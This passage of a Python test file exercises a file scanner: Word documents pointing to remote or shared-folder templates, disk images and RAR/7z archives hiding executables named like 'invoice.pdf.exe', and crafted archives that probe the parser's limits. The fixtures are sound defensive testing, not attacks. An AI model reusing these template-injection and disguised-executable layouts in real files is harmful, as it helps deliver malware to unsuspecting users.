    ("http:%5C%5Cfiles.example.com%5Ca.dotm", "files.example.com"),
    ("ftp://files.example.com/a.dotm", "files.example.com"),
    ("mhtml:ftp:%5C%5Cfiles.example.com%5Ca.html", "files.example.com"),
    # a website that Windows opens like a shared folder
    ("\\\\files.example.com@SSL\\DavWWWRoot\\a.dotm", "files.example.com"),
    ("\\\\files.example.com@8080\\share\\a.dotm", "files.example.com"),
    ("file://files.example.com/DavWWWRoot/a.dotm", "files.example.com"),
    (" mhtml:https://files.example.com/a.html!x-usc:https://files.example.com/a.html", "files.example.com"),
])
@pytest.mark.parametrize("kind", ["attachedTemplate", "oleObject", "frame"])
def test_a_document_that_fetches_a_template_or_an_object_is_danger(target, where, kind):
    r = inspect_file("letter.docx", docx(rels(target, kind)))
    assert r.verdict == "quarantine" and ids(r) == {"file.remote_template": "high"}
    assert where in r.findings[0]["excerpt"]


@pytest.mark.parametrize("target, where", [
    ("\\\\fileserver\\share\\a.dotm", "fileserver"),
    ("\\\\files.corp.example.com\\DavWWWRoots\\a.dotm", "files.corp.example.com"),
    ("//192.0.2.7/share/a.dotm", "192.0.2.7"),
    ("\\\\?\\UNC\\fileserver\\share\\a.dotm", "fileserver"),
    ("file://fileserver/share/a.dotm", "fileserver"),
    ("file:///\\\\fileserver\\share\\a.dotm", "fileserver"),
    ("file:///%5C%5Cfileserver%5Cshare%5Ca.dotm", "fileserver"),
    ("mhtml:file://fileserver/share/a.html", "fileserver"),
])
@pytest.mark.parametrize("kind", ["attachedTemplate", "oleObject", "frame"])
def test_a_document_with_a_template_or_an_object_in_a_shared_folder_is_caution(target, where, kind):
    r = inspect_file("letter.docx", docx(rels(target, kind)))
    assert ids(r) == {"file.shared_template": "medium"}
    assert where in r.findings[0]["excerpt"]


def test_a_letter_with_the_template_of_a_company_is_caution(tmp_path):
    letter = tmp_path / "offer.docx"
    letter.write_bytes(docx(rels("file:///\\\\fileserver\\Templates\\Company%20letter.dotm")))
    out, _ = call({"path": str(letter)})
    assert out["verdict"] == "caution" and "fileserver" in " ".join(out["advice"])


def test_a_remote_template_is_found_however_its_list_is_written():
    target = "https://files.example.com/a.dotm"
    for part in (rels(target, encoding="utf-16"), rels(target.replace("h", "&#104;")), rels(target)[:-16],
                 rels(target).replace(b"<Rel", b"<p:Rel").replace(b"</Rel", b"</p:Rel").replace(b"xmlns", b"xmlns:p")):
        assert ids(inspect_file("letter.docx", docx(part, "word/_rels/SETTINGS.XML.RELS"))) == {"file.remote_template": "high"}


@pytest.mark.parametrize("part", [
    rels("https://example.com/", "hyperlink"),
    rels("\\\\fileserver\\share\\prices.xlsx", "externalLinkPath"),
    rels("https://example.com/a.dotm", mode=""),  # a part of the document itself, whatever it's called
    rels("Normal.dotm"),
    rels("../templates/letter.dotm"),
    rels("C:\\Templates\\letter.dotm"),
    rels("file:///C:\\Program%20Files\\Templates\\letter.dotm"),
    rels("file://C:/Templates/letter.dotm"),
    rels("file:///Users/kim/Templates/letter.dotm"),
    rels("file://localhost/Users/kim/Templates/letter.dotm"),
    rels("\\\\?\\C:\\Templates\\letter.dotm"),
    b"", b"<", b"\0\1\2",
])
def test_a_document_with_links_or_a_template_of_its_own_computer_stays_ok(part):
    assert ids(inspect_file("letter.docx", docx(part))) == {}


def test_big_old_documents_dont_hide_a_program():
    big = ole(b"\0" * (30 * 1024 * 1024))
    data = zipped({**{f"{i}.doc": big for i in range(4)}, "zz.pdf": PROGRAM + b"\0" * (31 * 1024 * 1024)}, zipfile.ZIP_DEFLATED)
    assert ids(inspect_file("letters.zip", data))["file.disguised"] == "high"


# Disk images, which Windows opens like a folder

def iso(joliet=None, primary=None, udf=False, tail=b""):
    """An ISO 9660 image. Each tree: {name: bytes, or a tree for a folder}, for the Joliet names and the old ones."""
    data = bytearray(24 * 2048)

    def put(content):
        at = len(data) // 2048
        data.extend(content + b"\0" * (-len(content) % 2048))
        return at, len(content)

    def record(name, at, size, flags=0):
        r = b"\0" + at.to_bytes(4, "little") + at.to_bytes(4, "big") + size.to_bytes(4, "little") + size.to_bytes(4, "big")
        r += b"\0" * 7 + bytes([flags]) + b"\0\0\1\0\0\1" + bytes([len(name)]) + name
        r += b"\0" * (len(r) % 2 == 0)
        return bytes([len(r) + 1]) + r

    def folder(tree, encoding):
        records = record(b"\0", 0, 2048, 2) + record(b"\1", 0, 2048, 2)
        for name, content in tree.items():
            if isinstance(content, dict):
                new = record(name.encode(encoding), *folder(content, encoding), 2)
            else:
                new = record(f"{name};1".encode(encoding), *put(content))
            if len(records) % 2048 + len(new) > 2048:
                records += b"\0" * (-len(records) % 2048)
            records += new
        return put(records + b"\0" * (-len(records) % 2048))

    volumes = [(1, b"", primary or {}, "ascii")] + ([(2, b"%/E", joliet, "utf-16-be")] if joliet is not None else [])
    marks = []
    for kind, escapes, tree, encoding in volumes:
        d = bytearray(bytes([kind]) + b"CD001\1").ljust(2048, b"\0")
        d[88:88 + len(escapes)], d[128:130], d[156:190] = escapes, (2048).to_bytes(2, "little"), record(b"\0", *folder(tree, encoding), 2)
        marks.append(bytes(d))
    marks += [b"\xffCD001\1"] + [b"\0BEA01\1", b"\0NSR02\1", b"\0TEA01\1"] * udf
    for i, mark in enumerate(marks, 16):
        data[i * 2048:(i + 1) * 2048] = mark.ljust(2048, b"\0")
    return bytes(data) + tail


PHOTOS = {f"照片 {i}.jpg": b"\xff\xd8\xff" for i in range(200)}


@pytest.mark.parametrize("data, found", [
    (iso({"通知.lnk": b"L"}), {"file.archive_runs_code": "high"}),
    (iso({"文件": {"掃描": {"通知.pdf.exe": PROGRAM}}}), {"file.disguised": "high"}),
    (iso({"invoice.pdf": PROGRAM}), {"file.disguised": "high"}),
    (iso({**PHOTOS, "通知.scr": PROGRAM}), {"file.archive_runs_code": "high"}),
    (iso({"photos.zip": zipped({"a.exe": PROGRAM})}), {"file.archive_runs_code": "high"}),
    (iso({"通知.exe": PROGRAM}, {"README.TXT": b"a"}), {"file.archive_runs_code": "high"}),
    (iso(primary={"DOCS": {"INVOICE.EXE": PROGRAM}}), {"file.archive_runs_code": "high"}),
    (iso({"letter.doc": ole(entry("_VBA_PROJECT"))}), {"file.macros": "medium"}),
])
def test_a_program_in_a_disk_image_is_found(data, found):
    for name in ("photos.iso", "PHOTOS.IMG"):
        assert ids(inspect_file(name, data)) == found
    assert ids(inspect_file("photos.zip", zipped({"photos.iso": data}))) == found


def test_a_disk_image_of_photos_stays_ok():
    assert ids(inspect_file("photos.iso", iso(PHOTOS, {"README.TXT": b"a"}))) == {}
    assert ids(inspect_file("photos.zip", zipped({"photos.iso": iso({"2026": PHOTOS})}))) == {}


@pytest.mark.parametrize("data", [
    b"", b"\0" * 40_000, iso({"a.jpg": b""})[:33_000], iso({"a.jpg": b""}, udf=True),
    iso({"a.jpg": b""}).replace(b"CD001", b"CD002"),
])
def test_an_image_that_cant_be_listed_is_as_before(data):
    assert ids(inspect_file("disk.img", data)) == {}
    assert ids(inspect_file("disk.zip", zipped({"disk.img": data}))) == {"file.nested_archive": "medium"}


def test_a_crafted_image_is_read_within_bounds():
    data = bytearray(iso({"a": {"b": {"通知.exe": PROGRAM}}}))
    assert inspect_file("a.iso", bytes(data)).verdict == "quarantine"
    for at in range(24 * 2048, len(data)):  # every byte of the directories wrong, one at a time
        for wrong in (0, 255):
            inspect_file("a.iso", bytes(data[:at]) + bytes([wrong]) + bytes(data[at + 1:]))
    many = iso({f"{i}.txt": b"" for i in range(12_000)})
    assert ids(inspect_file("a.zip", zipped({"a.iso": many}, zipfile.ZIP_DEFLATED))) == {"file.nested_archive": "medium"}


# RAR 5 and 7z archives: the names and sizes their headers give

def rar(files, locked=(), hidden=False, end=True):
    """A RAR 5 archive of {name: bytes, or None for a folder}, stored. locked: names whose contents need a password."""
    def vint(n):
        return bytes([n & 127 | 128]) + vint(n >> 7) if n > 127 else bytes([n])

    def block(body):
        body = vint(len(body)) + body
        return zlib.crc32(body).to_bytes(4, "little") + body

    out = b"Rar!\x1a\x07\1\0" + (block(b"\4\0\0\0\x0f" + b"\0" * 16) if hidden else b"") + block(b"\1\0\0")
    for name, data in files.items():
        raw, extra = name.encode(), (b"\x30\1" + b"\0" * 47 if name in locked else b"")
        size = vint(len(data or b""))
        out += block(bytes([2, 3 if extra else 2]) + (vint(len(extra)) if extra else b"") + size
                     + bytes([3 if data is None else 2]) + size + b"\x20" + b"\0" * 4 + b"\0\1" + vint(len(raw)) + raw + extra)
        out += data or b""
    return out + (block(b"\5\0\0") if end else b"")


# Made by 7-Zip 25.01
SEVENZIPS = {name: base64.b64decode(data) for name, data in {
    "program": (  # invoice.pdf.exe and a photo
            "N3q8ryccAASbR9wzewAAAAAAAAAhAAAAAAAAAFd8wnoBAARNWv/Y/wAAAIEzB64P4OxyY2LTejR4Zaj6Vcx0HYlwsX7uq+HXuQJc"
            "8TEYHCv3UCnkhGbjn5iQX6qX9Ot5uX9UV7bVUvlIUuKka2suwjNgyV2JDJS5r+tsNgZCsSYtx4gPAWuiwMBjDqdkkAiiWR4A2ZVh"
            "QLgAAAAXBgkBCXIABwsBAAEjAwEBBV0AEAAADICGCgHx2iR7AAA="),
    "plain": (  # the same, with its database not packed (-mhc=off)
            "N3q8ryccAARPNGjwCQAAAAAAAACGAAAAAAAAAPHaJHsBAARNWv/Y/wABBAYAAQkJAAcLAQABISEBAAwFAAgNAgkCCgFdm7CPZU06"
            "JQAABQIZBAAAAAARMwBpAG4AdgBvAGkAYwBlAC4AcABkAGYALgBlAHgAZQAAAGdxR3IgADEALgBqAHAAZwAAABkAFBIBAHUIKviz"
            "mt0BdQgq+LOa3QEVCgEAIICkgSCApIEAAA=="),
    "photos": (  # two photos, one in a folder, an empty file and a folder named 工具.app
            "N3q8ryccAAQmYxdclQAAAAAAAAAiAAAAAAAAAFq9OAkBAAb/2P/g/9j/AAAAgTMHrg/Oha6S96Bt85fwn+Bzo/TAs0/CGh/8Lkc9"
            "vJ+rkwsSwFezZBFRmkQX9ElIWxqUMZxDD9yZNtwEpeABG/0fk4eAeNoFyXjVh3TGvyCN8v5vZoQOU3PgCkCmU47XXCANt9kEWoAp"
            "HqNk0ElYxVOONyffJ5fwGHmgqupc/lyM63ru8AAAABcGCwEJgIoABwsBAAEjAwEBBV0AEAAADIDKCgECjyK3AAA="),
    "locked": (  # a photo, encrypted
            "N3q8ryccAASN3e5+EAAAAAAAAABqAAAAAAAAALZb+OFKOvZ/ECdRCb0NYG94VcA3AQQGAAEJEAAHCwEAAiQG8QcBElMPZi8tDJs8"
            "4u5LMcjWjT81+CEhAQABAAwHAwAICgFlTTolAAAFARkBABETAGdxR3IgADEALgBqAHAAZwAAABkAFAoBAHUIKvizmt0BFQYBACCA"
            "pIEAAA=="),
    "hidden": (  # invoice.pdf.exe, encrypted with its name (-mhe=on)
            "N3q8ryccAAQwfMvgkAAAAAAAAAAvAAAAAAAAAG9kXf+62hEvCYWlmT+R08YC/uIRb3ieWvwZmC+yDVSoKZ9Uz56Qhz3DhkUq1qYq"
            "tHqTWXOiJ9rt+T2ljzwmJWriqtt+8JZNwQHaVhGKp5jGpMINHwAI9txCmxierEX6k+EgIK6oF+6xl8liCKs9WggMdCPDnMGsx0hQ"
            "VyMYmP1AnLCCANeL5IGnlxG7bmwdXVEOCUwXBhABCYCAAAcLAQABJAbxBwESUw/6jSwEcg2fnZbyyeHVIu9NDHoKAZ4wvu8AAA=="),
}.items()}


@pytest.mark.parametrize("data, found", [
    (rar({"invoice.pdf.exe": PROGRAM}), {"file.disguised": "high"}),
    (rar({**PHOTOS, "文件/通知.scr": PROGRAM}), {"file.archive_runs_code": "high"}),
    (rar({"通知.exe": PROGRAM}, end=False), {"file.archive_runs_code": "high"}),
    (SEVENZIPS["program"], {"file.disguised": "high"}),
    (SEVENZIPS["plain"], {"file.disguised": "high"}),
    (rar({"照片 1.jpg": b"\xff"}, locked={"照片 1.jpg"}), {"file.encrypted_archive": "medium"}),
    (rar({"invoice.pdf.exe": PROGRAM}, hidden=True), {"file.encrypted_archive": "medium"}),
    (SEVENZIPS["locked"], {"file.encrypted_archive": "medium"}),
    (SEVENZIPS["hidden"], {"file.encrypted_archive": "medium"}),
    (rar({"工具.app": None, **PHOTOS}), {}),
    (SEVENZIPS["photos"], {}),
])
def test_a_rar_or_7z_is_listed(data, found):
    for name in ("photos.rar", "photos.7z", "photos.zip"):  # it is opened by its bytes, whatever it's named
        assert ids(inspect_file(name, data)) == found
        assert ids(inspect_file("outer.zip", zipped({name: data}))) == found


@pytest.mark.parametrize("data", [
    rar({"a.exe": b""}).replace(b"\x07\1\0", b"\x07\0"), rar({})[:8] + b"\xff" * 90, SEVENZIPS["program"][:-40],
    SEVENZIPS["program"].replace(b"\3\1\1", b"\3\1\2"),
])
def test_an_archive_that_cant_be_listed_is_as_before(data):
    assert ids(inspect_file("photos.rar", data)) == {}
    assert ids(inspect_file("outer.zip", zipped({"photos.rar": data}))) == {"file.nested_archive": "medium"}


def test_an_archive_in_a_rar_is_caution():
    assert ids(inspect_file("a.rar", rar({"b.zip": zipped({"c.txt": b""})}))) == {"file.nested_archive": "medium"}


@pytest.mark.parametrize("data", [rar({"通知.exe": PROGRAM, "b.jpg": b"\xff"}, locked={"b.jpg"}), *SEVENZIPS.values()])
def test_a_damaged_rar_or_7z_raises_nothing(data):
    for at in range(8, len(data)):
        for wrong in (0, 1, 127, 255):
            inspect_file("a.rar", data[:at] + bytes([wrong]) + data[at + 1:])


def test_a_crafted_7z_is_read_within_bounds():
    database = b"\1\5\xe0\0\0\x10\x11\xf0\1\0\0\2\0" + b"\0" * (2 * HEADERS)  # a million names, and no end
    options = {"id": lzma.FILTER_LZMA1, "dict_size": 1 << 20, "lc": 3, "lp": 0, "pb": 2}
    packed = lzma.compress(database, lzma.FORMAT_RAW, filters=[options])
    sizes = [b"\xff" + len(b).to_bytes(8, "little") for b in (packed, database)]
    header = b"\x17\6\0\1\x09" + sizes[0] + b"\0\7\x0b\1\0\1\x23\3\1\1\5\x5d\0\0\x10\0\x0c" + sizes[1] + b"\0\0"
    data = b"7z\xbc\xaf\x27\x1c\0\4\0\0\0\0" + struct.pack("<QQ", len(packed), len(header)) + b"\0" * 4 + packed + header
    assert ids(inspect_file("a.7z", data)) == {}
    budget = [0, 0, 0, 0, HEADERS]
    files, more = sevenzip(io.BytesIO(data), budget)
    assert len(files) < 10_001 and more and budget[4] >= -len(header)
    many = zipped({**{f"{i}.7z": data for i in range(12)}, "zz.exe": PROGRAM})  # the last ones aren't read, the program is
    assert ids(inspect_file("a.zip", many)) == {"file.nested_archive": "medium", "file.archive_runs_code": "high"}


MILLION = b"\xe0\0\0\x10"  # as a 7z's database writes it
ONE_FOLDER = b"\7\x0b\1\0\1\1\0\x0c\1\0"


@pytest.mark.parametrize("database", [
    b"\6\0" + MILLION + b"\x09",  # packed streams
    b"\7\x0b" + MILLION + b"\0",  # folders
    b"\7\x0b\1\0" + MILLION,  # the ways one is packed
    b"\7\x0b\1\0\1\x11\0" + MILLION + b"\1",  # what one of them takes
    b"\7\x0b\1\0\1\x11\0\1" + MILLION,  # and gives
    ONE_FOLDER + b"\x08\x0d" + MILLION + b"\x09",  # files in a folder
    b"\7\x0b\2\0" + b"\1\1\0" * 2 + b"\x0c\1\1\0\x08\x0d" + b"\xa7\x10" * 2 + b"\x09",  # 10,000 in each of two
])
def test_a_7z_that_claims_a_million_of_something_is_left_there(database):
    h = io.BytesIO(database + b"\1" * 3_000_000)
    try:
        sevenzip_streams(h)
    except (IndexError, ValueError):
        pass
    assert h.tell() < 100_000


def test_a_7z_that_claims_too_many_files_is_caution():
    names = "".join(f"{i}.jpg\0" for i in range(3)).encode("utf-16-le")
    header = (b"\1\4" + ONE_FOLDER + b"\x08\x0d" + MILLION + b"\x09" + b"\1" * 0xfffff + b"\0\0\5" + MILLION
              + b"\x11" + bytes([len(names) + 1]) + b"\0" + names + b"\0\0")
    data = b"7z\xbc\xaf\x27\x1c\0\4\0\0\0\0" + struct.pack("<QQ", 0, len(header)) + b"\0" * 4 + header
    assert sevenzip(io.BytesIO(data), [0, 0, 0, 0, HEADERS]) == ([], True)
    assert ids(inspect_file("a.zip", zipped({"a.7z": data}))) == {"file.nested_archive": "medium"}
